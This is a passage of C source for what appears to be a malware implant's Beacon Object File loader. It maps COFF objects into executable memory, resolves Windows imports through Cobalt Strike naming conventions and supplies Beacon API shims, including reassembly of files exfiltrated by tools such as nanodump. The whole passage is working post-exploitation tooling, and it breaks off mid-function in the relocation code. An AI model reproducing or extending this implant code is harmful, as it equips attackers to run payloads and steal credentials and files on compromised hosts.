#include "bof.h"

#include "implant.h"
#include "pic_alloc.h"
#include "pic_api.h"
#include "pic_fmt.h"

#include <stdint.h>
#include <string.h>
#include <windows.h>

/*
 * BOF loader (wire task 22 "bof"; see docs/protocol.md "BOFs" and the
 * authoring ABI in bof.h). Parses a plain x64 COFF object (mingw -c
 * output, no PE headers), maps its sections into one VirtualAlloc'd
 * image, applies its section relocations, resolves the object's `go`
 * entry point - the Cobalt Strike signature `void go(PCHAR, ULONG)` -
 * and calls it with the task's argv packed into a datap blob (the
 * layout BeaconDataParse/Int/Extract consume). Output written through
 * the Beacon API shims (BeaconOutput / BeaconPrintf) lands in the
 * caller's strbuf (capped like every other task stream); loader errors
 * come back as a descriptive message.
 *
 * Relocation handling (x64 COFF, per-section entries - the VirtualAddress
 * is SECTION-relative here, unlike a PE image's .reloc):
 *   type 1  IMAGE_REL_AMD64_ADDR64 - 8-byte absolute address
 *   type 4  IMAGE_REL_AMD64_REL32  - 4-byte RIP-relative displacement
 * Anything else (type 0 padding included) is skipped. Symbol targets:
 * defined symbols (section number > 0) resolve inside the image;
 * undefined C_EXTERNAL symbols resolve through bof_import_lookup (bare
 * fixed-table names and Beacon shims, the CS MODULE$Function convention,
 * a last-resort system-module scan). External REL32 sites come in two
 * flavors, told apart by the symbol's name:
 *   - "__imp_X" (mingw's dllimport decoration): the site is an indirect
 *     call / memory operand through the import slot, so the displacement
 *     must target an 8-byte slot in the scratch tail holding the
 *     resolved pointer (the CPU loads it and calls/jumps/reads through
 *     it, exactly like a PE's IAT).
 *   - a bare name (plain extern): the site is a direct call/jump, which
 *     gets a 12-byte in-image trampoline (`mov rax, imm64; jmp rax`)
 *     instead of a raw displacement - the distance from an arbitrary
 *     VirtualAlloc base to a system DLL can exceed 2 GiB, the
 *     trampoline never can.
 */

#define BOF_MACHINE_X64 0x8664u  /* only x64 COFF objects are supported */
#define BOF_MAX_IMAGE   (16u * 1024u * 1024u) /* sanity cap on the image */
#define BOF_FILE_MAX    ((size_t)64 * 1024 * 1024) /* cap on a reassembled
                                                    * CALLBACK_FILE* exfil */
#define BOF_SCRATCH     8192u    /* import slot/trampoline tail past the image */
#define BOF_TRAP_SIZE   12u      /* mov rax, imm64; jmp rax */
#define BOF_SLOT_SIZE   8u       /* one resolved import pointer (dllimport) */

/* COFF symbol-table storage classes / section numbers we care about. */
#define BOF_SYM_C_EXT   2  /* external (defined or undefined import) */
#define BOF_SEC_NONE    0  /* undefined symbol: section number 0 */

/* Little-endian readers over the raw object (tasks.c's blob_rd16/32). */
static uint16_t bof_rd16(const unsigned char *p)
{
    return (uint16_t)(p[0] | (p[1] << 8));
}

static uint32_t bof_rd32(const unsigned char *p)
{
    return (uint32_t)p[0] | ((uint32_t)p[1] << 8) | ((uint32_t)p[2] << 16) |
           ((uint32_t)p[3] << 24);
}

/* Section-header field offsets (40-byte records). */
#define SEC_VSIZE    8  /* VirtualSize */
#define SEC_VADDR    12 /* VirtualAddress */
#define SEC_RAWSIZE  16 /* SizeOfRawData */
#define SEC_RAWOFF   20 /* PointerToRawData */
#define SEC_RELOFF   24 /* PointerToRelocations */
#define SEC_NRELOC   32 /* NumberOfRelocations (u16) */

/* Symbol-table record offsets (18-byte records). */
#define SYM_VALUE    8  /* u32: offset within its section */
#define SYM_SECNUM   12 /* i16: section number (0 = undefined) */
#define SYM_STORAGE  16 /* u8: storage class */
#define SYM_NAUX     17 /* u8: auxiliary symbols that follow */

/* ---- run context (Beacon output sink + error buffer) --------------------- */

typedef struct {
    strbuf *out;       /* BOF output capture (never NULL) */
    int     truncated; /* output hit the IMPLANT_MAX_OUTPUT cap */
    /* CALLBACK_FILE* exfil reassembly (bof.h): one slot per run - a new
     * CALLBACK_FILE replaces whatever it held; bof_run hands the slot's
     * contents to its caller when go() returns. The file buffer is
     * binary-safe (strbuf tracks len separately from the NUL term). */
    strbuf  file;
    char   *file_name;  /* name from CALLBACK_FILE (NULL until one lands) */
    int     file_capped; /* BOF_FILE_MAX clipped the file (noted once) */
} bof_ctx;

static bof_ctx g_bof; /* .bss: one BOF runs at a time (task dispatch) */

/* Appends n bytes of BOF output to the capture buffer (the 1 MiB cap and
 * truncation flag every other task stream shares). */
static void bof_append(const char *data, size_t n)
{
    if (!n) {
        return;
    }
    if (g_bof.out->len >= IMPLANT_MAX_OUTPUT) {
        g_bof.truncated = 1;
        return;
    }
    size_t room = IMPLANT_MAX_OUTPUT - g_bof.out->len;
    if (n > room) {
        n = room;
        g_bof.truncated = 1;
    }
    sb_append(g_bof.out, data, n);
}

/* Formats into a stack buffer and appends it to the capture; shared by
 * BeaconPrintf and BeaconFormatPrintf. Returns nothing (a negative or
 * oversized format result is clipped/dropped - one bad line never kills
 * the task). */
static void bof_emit_formatted(const char *fmt, va_list ap)
{
    char stack[1024];
    int n = pic_vsnprintf(stack, sizeof(stack), fmt, ap);
    if (n <= 0) {
        return;
    }
    if ((size_t)n >= sizeof(stack)) {
        n = (int)sizeof(stack) - 1; /* one overlong line: clip it */
    }
    bof_append(stack, (size_t)n);
}

/*
 * Cobalt Strike Beacon API shims (beacon.h). CS BOFs buffer their output
 * (cs-situational-awareness-bof's base.c accumulates into a static buffer
 * and flushes it through BeaconOutput(CALLBACK_OUTPUT, buf, len); a few
 * call BeaconPrintf directly). Output/error callback types land in the
 * task's stdout - the operator sees one stream either way. The file
 * callback types (bof.h's CALLBACK_FILE / _WRITE / _CLOSE; nanodump's
 * download_file is the reference producer) reassemble an exfiltrated
 * file in the run-context slot instead of touching stdout.
 */

/* Clears the exfil slot (name + bytes + cap note). Safe on a zeroed
 * context (xfree(NULL) / sb_free of an empty strbuf). */
static void bof_file_reset(void)
{
    xfree(g_bof.file_name);
    g_bof.file_name = NULL;
    sb_free(&g_bof.file);
    g_bof.file_capped = 0;
}

static void bof_beacon_output_impl(int type, const char *data, int len)
{
    if (!data || len <= 0) {
        return;
    }
    const unsigned char *p = (const unsigned char *)data;
    size_t n = (size_t)len;

    if (type == CALLBACK_FILE) {
        /* [u32be fileId][u32be fileLength][name bytes] - the nanodump
         * framing does NOT NUL-terminate the name; cut there anyway if
         * one shows up. The big-endian id/length need no parsing: one
         * slot tracks the file, so the id is implicit. A new open
         * replaces the slot (one file per run). */
        static const char note[] = "[bof] malformed CALLBACK_FILE\n";
        static const char oom[] = "[bof] oom (file name)\n";
        if (n < 8) {
            bof_append(note, sizeof(note) - 1);
            return;
        }
        bof_file_reset();
        size_t name_len = n - 8;
        for (size_t i = 0; i < name_len; i++) {
            if (p[8 + i] == '\0') {
                name_len = i;
                break;
            }
        }
        g_bof.file_name = (char *)xmalloc(name_len + 1);
        if (!g_bof.file_name) {
            bof_append(oom, sizeof(oom) - 1);
            return;
        }
        memcpy(g_bof.file_name, p + 8, name_len);
        g_bof.file_name[name_len] = '\0';
        return;
    }
    if (type == CALLBACK_FILE_WRITE) {
        /* [u32be fileId][raw chunk] - appended in order (nanodump
         * streams sequentially; there are no offsets to reorder by).
         * Capped so a runaway BOF cannot exhaust the implant heap. */
        if (n < 4) {
            return;
        }
        size_t chunk = n - 4;
        if (g_bof.file.len + chunk > BOF_FILE_MAX) {
            chunk = BOF_FILE_MAX - g_bof.file.len;
            if (!g_bof.file_capped) {
                g_bof.file_capped = 1;
                static const char capped[] = "\n...[file truncated at 64 MiB]";
                bof_append(capped, sizeof(capped) - 1);
            }
        }
        sb_append(&g_bof.file, p + 4, chunk);
        return;
    }
    if (type == CALLBACK_FILE_CLOSE) {
        /* [u32be fileId]: finalize. The slot keeps name + bytes for
         * bof_run to hand off (a later CALLBACK_FILE would replace
         * them); the payload needs no parsing. */
        return;
    }
    bof_append(data, n);
}

static void bof_beacon_printf_impl(int type, char *fmt, ...)
{
    (void)type;
    va_list ap;
    va_start(ap, fmt);
    bof_emit_formatted(fmt, ap);
    va_end(ap);
}

/* ---- datap API shims (beacon.h) ------------------------------------------
 *
 * The blob bof_run packs for go() is the bof_pack field sequence: per
 * argument [int32 len][len bytes, NUL included] with no count prefix,
 * plus one NUL terminator byte after the last field. The shims walk it
 * exactly like Cobalt Strike's datap parser: BeaconDataInt/Short
 * consume raw little-endian fields in sequence (0 past the end),
 * BeaconDataExtract consumes a length-prefixed chunk and returns a
 * pointer INTO the blob (empty string past the end - stock SA BOFs
 * dereference that, e.g. nslookup's server check).
 */
static void bof_data_parse_impl(datap *parser, char *buffer, int size)
{
    parser->original = buffer;
    parser->buffer = buffer;
    parser->length = size;
    parser->size = size;
}

static int bof_data_int_impl(datap *parser)
{
    if (parser->length >= 4) {
        int v = (int)bof_rd32((const unsigned char *)parser->buffer);
        parser->buffer += 4;
        parser->length -= 4;
        return v;
    }
    return 0;
}

static short bof_data_short_impl(datap *parser)
{
    if (parser->length >= 2) {
        short v = (short)bof_rd16((const unsigned char *)parser->buffer);
        parser->buffer += 2;
        parser->length -= 2;
        return v;
    }
    return 0;
}

static int bof_data_length_impl(datap *parser)
{
    return parser->length;
}

static char *bof_data_extract_impl(datap *parser, int *size)
{
    int len = 0;
    if (parser->length >= 4) {
        len = (int)bof_rd32((const unsigned char *)parser->buffer);
        parser->buffer += 4;
        parser->length -= 4;
    }
    if (len < 0) {
        len = 0;
    }
    if (len > parser->length) {
        len = parser->length; /* truncated tail: hand back what's there */
    }
    char *out = parser->buffer;
    parser->buffer += len;
    parser->length -= len;
    if (size) {
        *size = len;
    }
    return out;
}

/* ---- format API shims (beacon.h) ------------------------------------------
 *
 * Accumulation buffers for BOFs that build output before flushing it
 * (the CS pattern: BeaconFormatAlloc/Printf/Append, then BeaconOutput
 * on BeaconFormatToString). Backed by the implant's PIC allocator; the
 * BOF owns the lifecycle (Alloc/Free), like in Cobalt Strike.
 */
static void bof_format_alloc_impl(formatp *format, int maxsz)
{
    if (maxsz < 0) {
        maxsz = 0;
    }
    char *buf = (char *)xmalloc((size_t)maxsz + 1); /* +1: kept NUL-terminated */
    format->original = buf;
    format->buffer = buf;
    format->length = 0;
    format->size = maxsz;
    if (buf) {
        buf[0] = '\0';
    }
}

static void bof_format_reset_impl(formatp *format)
{
    if (!format->original) {
        return;
    }
    format->buffer = format->original;
    format->length = 0;
    format->original[0] = '\0';
}

static void bof_format_free_impl(formatp *format)
{
    if (format->original) {
        xfree(format->original);
    }
    format->original = NULL;
    format->buffer = NULL;
    format->length = 0;
    format->size = 0;
}

static void bof_format_append_impl(formatp *format, char *text, int len)
{
    if (!format->original || !text || len <= 0 || len > format->size - format->length) {
        return; /* no format, no text, or no room: drop (CS semantics) */
    }
    memcpy(format->buffer, text, (size_t)len);
    format->buffer += len;
    format->length += len;
    format->buffer[0] = '\0'; /* capacity is maxsz+1, so always in bounds */
}

static void bof_format_printf_impl(formatp *format, char *fmt, ...)
{
    char stack[1024];
    va_list ap;
    va_start(ap, fmt);
    int n = pic_vsnprintf(stack, sizeof(stack), fmt, ap);
    va_end(ap);
    if (n <= 0) {
        return;
    }
    if (n >= (int)sizeof(stack)) {
        n = (int)sizeof(stack) - 1;
    }
    bof_format_append_impl(format, stack, n);
}

static char *bof_format_to_string_impl(formatp *format, int *size)
{
    if (size) {
        *size = format->length;
    }
    return format->original ? format->original : (char *)"";
}

static void bof_format_int_impl(formatp *format, int value)
{
    unsigned char tmp[4];
    tmp[0] = (unsigned char)(value & 0xff);
    tmp[1] = (unsigned char)((value >> 8) & 0xff);
    tmp[2] = (unsigned char)((value >> 16) & 0xff);
    tmp[3] = (unsigned char)((value >> 24) & 0xff);
    bof_format_append_impl(format, (char *)tmp, 4);
}

/* ---- import resolution -------------------------------------------------- */

/*
 * Resolves one undefined external symbol. Three naming conventions, in
 * order:
 *
 *   1. mingw's dllimport decoration first: the CS BOF repos declare their
 *      imports WINBASEAPI/DECLSPEC_IMPORT, so mingw emits the reference
 *      as __imp_<name> - strip that prefix before anything else (the
 *      shims and table below then see the bare name).
 *   2. Bare names against the fixed table (Sleep / VirtualAlloc /
 *      VirtualFree / GetTickCount64 - the authoring ABI in bof.h) plus
 *      the Cobalt Strike Beacon API shims (the datap / format / output
 *      subset declared in bof.h).
 *   3. The CS MODULE$Function convention (bofdefs.h: KERNEL32$
 *      GetCurrentProcess, MSVCRT$calloc, SECUR32$GetUserNameExA, ...):
 *      the module token maps to "<token>.dll" (case-insensitive), pulled
 *      in GetModuleHandleA-first / LoadLibraryA-second, the function via
 *      GetProcAddress.
 *
 * A bare name outside the fixed table gets a last-resort scan of the
 * common system modules, so a BOF may also declare plain WinAPI externs
 * without the $ convention. Resolution happens at relocation time (not a
 * pre-initialized pointer table: that would need data relocations in the
 * PIC blob build); a NULL slot (module stripped on the host) or a failed
 * lookup makes the import unresolvable - the task fails with the name.
 */
static void *bof_import_lookup(const char *name)
{
    if (strncmp(name, "__imp_", 6) == 0) {
        name += 6;
    }

    /* v1 fixed table (the authoring ABI's documented externs). */
    if (strcmp(name, "Sleep") == 0) {
        return (void *)api.Sleep;
    }
    if (strcmp(name, "VirtualAlloc") == 0) {
        return (void *)api.VirtualAlloc;
    }
    if (strcmp(name, "VirtualFree") == 0) {
        return (void *)api.VirtualFree;
    }
    if (strcmp(name, "GetTickCount64") == 0) {
        return (void *)api.GetTickCount64;
    }

    /* Cobalt Strike Beacon API shims (datap / format / output). */
    if (strcmp(name, "BeaconOutput") == 0) {
        return (void *)bof_beacon_output_impl;
    }
    if (strcmp(name, "BeaconPrintf") == 0) {
        return (void *)bof_beacon_printf_impl;
    }
    if (strcmp(name, "BeaconDataParse") == 0) {
        return (void *)bof_data_parse_impl;
    }
    if (strcmp(name, "BeaconDataInt") == 0) {
        return (void *)bof_data_int_impl;
    }
    if (strcmp(name, "BeaconDataShort") == 0) {
        return (void *)bof_data_short_impl;
    }
    if (strcmp(name, "BeaconDataLength") == 0) {
        return (void *)bof_data_length_impl;
    }
    if (strcmp(name, "BeaconDataExtract") == 0) {
        return (void *)bof_data_extract_impl;
    }
    if (strcmp(name, "BeaconFormatAlloc") == 0) {
        return (void *)bof_format_alloc_impl;
    }
    if (strcmp(name, "BeaconFormatReset") == 0) {
        return (void *)bof_format_reset_impl;
    }
    if (strcmp(name, "BeaconFormatFree") == 0) {
        return (void *)bof_format_free_impl;
    }
    if (strcmp(name, "BeaconFormatAppend") == 0) {
        return (void *)bof_format_append_impl;
    }
    if (strcmp(name, "BeaconFormatPrintf") == 0) {
        return (void *)bof_format_printf_impl;
    }
    if (strcmp(name, "BeaconFormatToString") == 0) {
        return (void *)bof_format_to_string_impl;
    }
    if (strcmp(name, "BeaconFormatInt") == 0) {
        return (void *)bof_format_int_impl;
    }

    if (!api.GetProcAddress) {
        return NULL;
    }

    const char *mod_sep = strchr(name, '$');
    if (mod_sep) {
        /* CS MODULE$Function convention. */
        char mod[64];
        size_t modlen = (size_t)(mod_sep - name);
        if (modlen && modlen < sizeof(mod) - 4) {
            for (size_t i = 0; i < modlen; i++) {
                char c = name[i];
                mod[i] = (char)(c >= 'A' && c <= 'Z' ? c + 32 : c);
            }
            memcpy(mod + modlen, ".dll", 4);
            mod[modlen + 4] = '\0';
            HMODULE h = NULL;
            if (api.GetModuleHandleA) {
                h = api.GetModuleHandleA(mod);
            }
            if (!h && api.LoadLibraryA) {
                h = api.LoadLibraryA(mod);
            }
            if (h) {
                void *fn = (void *)api.GetProcAddress(h, mod_sep + 1);
                if (fn) {
                    return fn;
                }
            }
        }
        return NULL; /* a $ name that missed: don't fall through */
    }

    /* Bare-name last resort: the common system modules (the implant's own
     * PIC loader has most of them resident already). */
    static const char *const mods[] = {
        "kernel32.dll", "advapi32.dll", "msvcrt.dll", "ntdll.dll",
        "secur32.dll", "ws2_32.dll", "iphlpapi.dll", "user32.dll",
        "gdi32.dll"
    };
    for (size_t i = 0; i < sizeof(mods) / sizeof(mods[0]); i++) {
        HMODULE h = api.GetModuleHandleA ? api.GetModuleHandleA(mods[i])
                                         : NULL;
        if (!h && api.LoadLibraryA) {
            h = api.LoadLibraryA(mods[i]);
        }
        if (!h) {
            continue;
        }
        void *fn = (void *)api.GetProcAddress(h, name);
        if (fn) {
            return fn;
        }
    }
    return NULL;
}

/* ---- symbol lookup ----------------------------------------------------- */

/*
 * Resolves one symbol-table record's name. Long names (> 8 chars) are
 * stored as a 4-byte offset into the string table in the name field's
 * SECOND word (the first is zero); short names sit inline, NUL-padded.
 * Returns a pointer into the object buffer (or the string table).
 *
 * strtab_len is the table's declared length: the table itself is
 * length-checked at parse time, but the OFFSET was not - a long-name
 * symbol pointing past it made the strcmp / error formatting read out
 * of bounds. A malformed name (offset or its NUL outside the table)
 * reads as "": it then fails the 'go' match / the import lookup with a
 * descriptive error instead of scribbling.
 */
static const char *bof_sym_name(const unsigned char *sym,
                                const unsigned char *strtab,
                                size_t strtab_len)
{
    if (sym[0] == 0 && sym[1] == 0 && sym[2] == 0 && sym[3] == 0) {
        uint32_t off = bof_rd32(sym + 4);
        if ((size_t)off >= strtab_len) {
            return "";
        }
        size_t i = off;
        while (i < strtab_len && strtab[i] != 0) {
            i++;
        }
        if (i >= strtab_len) {
            return ""; /* no terminator inside the table */
        }
        return (const char *)(strtab + off);
    }
    return (const char *)sym;
}

/* ---- datap blob packing (the bof.h field layout) ------------------------- */

/*
 * Parses one typed argument's integer text (decimal, or 0x-prefixed hex;
 * an optional sign) into *out. Returns 0 on success, -1 on an empty /
 * malformed / overflowing value. Hand-rolled like the rest of the loader:
 * no libc strtoll dependency, and the pack messages can name the exact
 * argument that failed.
 */
static int bof_parse_int(const char *s, long long *out)
{
    if (!s || !*s) {
        return -1;
    }
    int neg = 0;
    if (*s == '-' || *s == '+') {
        neg = (*s == '-');
        s++;
    }
    long long v = 0;
    if ((unsigned char)s[0] == '0' && (s[1] == 'x' || s[1] == 'X')) {
        s += 2;
        if (!*s) {
            return -1;
        }
        for (; *s; s++) {
            int d;
            if (*s >= '0' && *s <= '9') {
                d = *s - '0';
            } else if (*s >= 'a' && *s <= 'f') {
                d = *s - 'a' + 10;
            } else if (*s >= 'A' && *s <= 'F') {
                d = *s - 'A' + 10;
            } else {
                return -1;
            }
            if (v > (INT64_MAX - d) / 16) {
                return -1;
            }
            v = v * 16 + d;
        }
    } else {
        for (; *s; s++) {
            if (*s < '0' || *s > '9') {
                return -1;
            }
            int d = *s - '0';
            if (v > (INT64_MAX - d) / 10) {
                return -1;
            }
            v = v * 10 + d;
        }
    }
    *out = neg ? -v : v;
    return 0;
}

/*
 * Packs argv into the datap blob bof_run hands go() - the bof_pack field
 * sequence (bof.h): one field per argument, *format* selecting each one's
 * layout ('z' default / 'Z' wide / 'b' raw blob / 'i' raw int32 / 's' raw
 * int16), plus one NUL terminator byte after the last field. NULL or ""
 * format packs every argument as a string field (the pre-typed-args
 * behavior). Returns a malloc'd blob; *out_len is the field-sequence
 * length (terminator excluded). On failure returns NULL with a
 * descriptive message in err/errlen.
 */
static char *bof_pack_blob(int argc, char **argv, const char *format,
                           size_t *out_len, char *err, size_t errlen)
{
    /* One format char per argument; an absent or short format falls
     * back to 'z' (the default) for the trailing arguments. */
    size_t fmtlen = format ? strlen(format) : 0;
#define BOF_FMT(i) ((size_t)(i) < fmtlen ? format[i] : 'z')

    /* Pass 1: validate the typed values and total the field sizes. */
    size_t blob_len = 0;
    for (int i = 0; i < argc; i++) {
        char c = BOF_FMT(i);
        if (c == 'z') {
            blob_len += 4 + strlen(argv[i]) + 1;
        } else if (c == 'b') {
            blob_len += 4 + strlen(argv[i]);
        } else if (c == 'i') {
            long long v;
            if (bof_parse_int(argv[i], &v) || v < INT32_MIN || v > INT32_MAX) {
                pic_snprintf(err, errlen, "bof arg %d: '%s' is not an int32",
                             i, argv[i]);
                return NULL;
            }
            blob_len += 4;
        } else if (c == 's') {
            long long v;
            if (bof_parse_int(argv[i], &v) || v < INT16_MIN || v > INT16_MAX) {
                pic_snprintf(err, errlen, "bof arg %d: '%s' is out of short range",
                             i, argv[i]);
                return NULL;
            }
            blob_len += 2;
        } else if (c == 'Z') {
            int wchars = api.MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, NULL, 0);
            if (wchars <= 0) {
                pic_snprintf(err, errlen, "bof arg %d: wide conversion failed (error %lu)",
                             i, (unsigned long)api.GetLastError());
                return NULL;
            }
            blob_len += 4 + (size_t)wchars * 2;
        } else {
            pic_snprintf(err, errlen,
                         "bof arg %d: unknown format char '%c' (expected z/Z/i/s/b)",
                         i, c);
            return NULL;
        }
    }

    char *blob = (char *)xmalloc(blob_len + 1);
    if (!blob) {
        pic_snprintf(err, errlen, "oom packing bof arguments");
        return NULL;
    }
    unsigned char *p = (unsigned char *)blob;
#define BOF_WR32(v)                                            \
    do {                                                       \
        uint32_t _w = (uint32_t)(v);                           \
        p[0] = (unsigned char)(_w & 0xff);                     \
        p[1] = (unsigned char)((_w >> 8) & 0xff);              \
        p[2] = (unsigned char)((_w >> 16) & 0xff);             \
        p[3] = (unsigned char)((_w >> 24) & 0xff);             \
        p += 4;                                                \
    } while (0)
#define BOF_WR16(v)                                            \
    do {                                                       \
        uint16_t _w = (uint16_t)(v);                           \
        p[0] = (unsigned char)(_w & 0xff);                     \
        p[1] = (unsigned char)((_w >> 8) & 0xff);              \
        p += 2;                                                \
    } while (0)

    /* Pass 2: write the fields (typed values were validated above, so the
     * second parse cannot fail). */
    for (int i = 0; i < argc; i++) {
        char c = BOF_FMT(i);
        if (c == 'z') {
            size_t alen = strlen(argv[i]) + 1; /* NUL counted in len */
            BOF_WR32(alen);
            memcpy(p, argv[i], alen);
            p += alen;
        } else if (c == 'b') {
            size_t blen = strlen(argv[i]); /* raw bytes, no terminator */
            BOF_WR32(blen);
            memcpy(p, argv[i], blen);
            p += blen;
        } else if (c == 'i') {
            long long v;
            bof_parse_int(argv[i], &v);
            BOF_WR32((uint32_t)(int32_t)v); /* raw, no length prefix */
        } else if (c == 's') {
            long long v;
            bof_parse_int(argv[i], &v);
            BOF_WR16((uint16_t)(int16_t)v); /* raw, no length prefix */
        } else { /* 'Z' */
            int wchars = api.MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, NULL, 0);
            wchar_t *wide = (wchar_t *)xmalloc((size_t)wchars * sizeof(wchar_t));
            if (!wide ||
                api.MultiByteToWideChar(CP_UTF8, 0, argv[i], -1, wide, wchars) == 0) {
                xfree(wide);
                pic_snprintf(err, errlen, "bof arg %d: wide conversion failed (error %lu)",
                             i, (unsigned long)api.GetLastError());
                xfree(blob);
                return NULL;
            }
            BOF_WR32((size_t)wchars * 2); /* len counts the double NUL */
            memcpy(p, wide, (size_t)wchars * 2);
            p += (size_t)wchars * 2;
            xfree(wide);
        }
    }
#undef BOF_WR16
#undef BOF_WR32
#undef BOF_FMT
    blob[blob_len] = '\0'; /* safe end-of-buffer reads */
    *out_len = blob_len;
    return blob;
}

/* ---- the loader --------------------------------------------------------- */

/*
 * Loads and runs one COFF object. *out receives the BOF's output (the
 * caller sb_init's it; a truncated run appends "...[truncated]"). *format
 * is the bof_pack schema for argv (one char per argument; NULL = all
 * string fields - see bof.h). On failure returns -1 and NUL-terminates a
 * descriptive message into *err (errlen bytes); *out may hold partial
 * output. Success returns 0.
 */
int bof_run(const void *blob, size_t len, int argc, char **argv,
            const char *format, strbuf *out, char *err, size_t errlen,
            bof_file *file)
{
    const unsigned char *f = (const unsigned char *)blob;
#define BOF_FAIL(...)                                                    \
    do {                                                                \
        pic_snprintf((err), (errlen), __VA_ARGS__);                     \
        (err)[(errlen) - 1] = '\0';                                     \
        if (base) {                                                     \
            api.VirtualFree(base, 0, MEM_RELEASE);                      \
        }                                                               \
        return -1;                                                      \
    } while (0)

    unsigned char *base = NULL;
    /* The exfil slot is always clean at entry (a previous run handed its
     * file off or freed it; defensive reset regardless). Failure paths
     * (BOF_FAIL) never run go(), so they cannot leak a slot either. */
    bof_file_reset();

    /* ---- file header ---------------------------------------------------- */
    if (len < 20) {
        BOF_FAIL("not a COFF object (too short)");
    }
    uint16_t machine = bof_rd16(f);
    uint16_t nsec = bof_rd16(f + 2);
    uint32_t symoff = bof_rd32(f + 8);
    uint32_t nsyms = bof_rd32(f + 12);
    uint16_t optsize = bof_rd16(f + 16);
    if (machine != BOF_MACHINE_X64) {
        BOF_FAIL("COFF machine 0x%04x is not x64 (0x8664)", machine);
    }
    if (nsec == 0 || nsec > 512) {
        BOF_FAIL("COFF section count %u out of range", nsec);
    }
    if ((size_t)20 + optsize + (size_t)nsec * 40 > len) {
        BOF_FAIL("truncated COFF headers");
    }
    const unsigned char *secoff = f + 20 + optsize;

    /* Section layout: a COFF object's VirtualAddress fields are all zero
     * (sections are identified by index + raw-data offset), so the loader
     * lays them out itself — in section order, each 16-byte aligned — and
     * re-resolves every section-relative address (symbol values,
     * relocation fixups, the `go` entry) against that map. */
    uint32_t layout[512]; /* nsec <= 512, checked above */
    /* 64-bit accumulation: on i386 size_t is 32 bits, and a crafted
     * pair of sections (VirtualSize 0x80001000 + raw 0x100) wrapped the
     * cursor to a small image while layout[] kept the huge offsets -
     * the copy then wrote far past the allocation. Every section's
     * offset and span is checked against the image cap INSIDE the
     * loop, before anything is allocated or copied. */
    uint64_t cursor = 0;
    for (uint16_t i = 0; i < nsec; i++) {
        const unsigned char *s = secoff + (size_t)i * 40;
        uint32_t vsize = bof_rd32(s + SEC_VSIZE);
        uint32_t rawsize = bof_rd32(s + SEC_RAWSIZE);
        uint32_t rawoff = bof_rd32(s + SEC_RAWOFF);
        uint64_t span = vsize > rawsize ? vsize : rawsize;
        if (rawsize && (uint64_t)rawoff + rawsize > len) {
            BOF_FAIL("truncated section data (section %u)", i);
        }
        if (cursor + span > BOF_MAX_IMAGE) {
            BOF_FAIL("COFF image size out of range (section %u)", i);
        }
        layout[i] = (uint32_t)cursor;
        cursor = (cursor + span + 15u) & ~(uint64_t)15u;
        if (cursor > BOF_MAX_IMAGE) {
            BOF_FAIL("COFF image size %lu out of range",
                     (unsigned long)cursor);
        }
    }
    size_t image_len = (size_t)cursor;
    if (image_len == 0) {
        BOF_FAIL("COFF image is empty");
    }

    /* symbol + string tables */
    if ((size_t)symoff + (size_t)nsyms * 18 > len) {
        BOF_FAIL("truncated COFF symbol table");
    }
    const unsigned char *symtab = f + symoff;
    size_t stroff = (size_t)symoff + (size_t)nsyms * 18;
    if (stroff + 4 > len) {
        BOF_FAIL("truncated COFF string table");
    }
    uint32_t strlen_field = bof_rd32(f + stroff);
    if ((size_t)stroff + strlen_field > len) {
        BOF_FAIL("truncated COFF string table");
    }
    const unsigned char *strtab = f + stroff;

    /* ---- map + copy sections -------------------------------------------- */
    /* image_len + a scratch tail for the import trampolines (below). */
    base = (unsigned char *)api.VirtualAlloc(NULL, image_len + BOF_SCRATCH,
                                             MEM_COMMIT | MEM_RESERVE,
                                             PAGE_EXECUTE_READWRITE);
    if (!base) {
        BOF_FAIL("VirtualAlloc(%lu) failed (error %lu)",
                 (unsigned long)(image_len + BOF_SCRATCH),
                 (unsigned long)api.GetLastError());
    }
    memset(base, 0, image_len); /* .bss and section padding read as zero */
    size_t scratch_used = 0;     /* trampoline area: base + image_len + n */
    for (uint16_t i = 0; i < nsec; i++) {
        const unsigned char *s = secoff + (size_t)i * 40;
        uint32_t rawsize = bof_rd32(s + SEC_RAWSIZE);
        uint32_t rawoff = bof_rd32(s + SEC_RAWOFF);
        if (rawsize) {
            memcpy(base + layout[i], f + rawoff, rawsize);
        }
    }

    /* ---- relocations ---------------------------------------------------- */
    for (uint16_t i = 0; i < nsec; i++) {
        const unsigned char *s = secoff + (size_t)i * 40;
        uint32_t reloff = bof_rd32(s + SEC_RELOFF);
        uint16_t nreloc = bof_rd16(s + SEC_NRELOC);
        uint32_t sec_off = layout[i];
        if (!nreloc) {
            continue;
        }
        if ((size_t)reloff + (size_t)nreloc * 10 > len) {
            BOF_FAIL("truncated relocation block (section %u)", i);
        }
        for (uint16_t r = 0; r < nreloc; r++) {
            const unsigned char *e = f + reloff + (size_t)r * 10;
            uint32_t va = bof_rd32(e);       /* section-relative */
            uint32_t symidx = bof_rd32(e + 4);
            uint16_t type = bof_rd16(e + 8);
            if (type == 0) {
                continue; /* padding */
            }
            size_t fixw = type == 1 ? 8 : 4; /* ADDR64 vs REL32 */
            if (type != 1 && type != 4) {
                continue; /* unsupported type: leave the bytes as-is */
            }
            /* Fixup site inside the image (bounds-checked). */
            uint64_t fixoff = (uint64_t)sec_off + va;
            if (fixoff + fixw > image_len) {
                BOF_FAIL("relocation past the image (section %u)", i);
            }
            unsigned char *fix = base + fixoff;
            /* The fixup site's raw content is the relocation's implicit
             * addend (COFF has no addend field): a `lea` at a string
             * literal carries the string's offset within its section
             * here while the relocation names the section symbol. */
            int32_t addend = (int32_t)bof_rd32(fix);

            /* Symbol target: defined symbols resolve to an image-relative
             * address (the base is added at the fixup), undefined externs
             * to the implant's resolved function pointer. */
            if (symidx >= nsyms) {
                BOF_FAIL("relocation symbol index %u out of range", symidx);
            }
            const unsigned char *sym = symtab + (size_t)symidx * 18;
            int16_t secnum = (int16_t)bof_rd16(sym + SYM_SECNUM);
            uint8_t storage = sym[SYM_STORAGE];
            uint64_t img_target = 0; /* image-relative (defined symbols) */
            uint64_t fn_target = 0;  /* absolute pointer (imports) */
            int external = 0;        /* target outside the image */
            int ext_iat = 0;         /* import referenced via its __imp_ slot */
            if (secnum > 0) {
                /* Defined: section layout offset + symbol value. */
                if ((uint16_t)secnum > nsec) {
                    BOF_FAIL("relocation symbol section %d out of range",
                             secnum);
                }
                img_target = (uint64_t)layout[secnum - 1] +
                             bof_rd32(sym + SYM_VALUE);
                /* Bounded (small slack for end-marker symbols a few
                 * bytes past the last section): the fixup WRITE is
                 * bounds-checked at the site, this rejects crafted
                 * wild targets early instead of computing them. */
                if (img_target > (uint64_t)image_len + 64) {
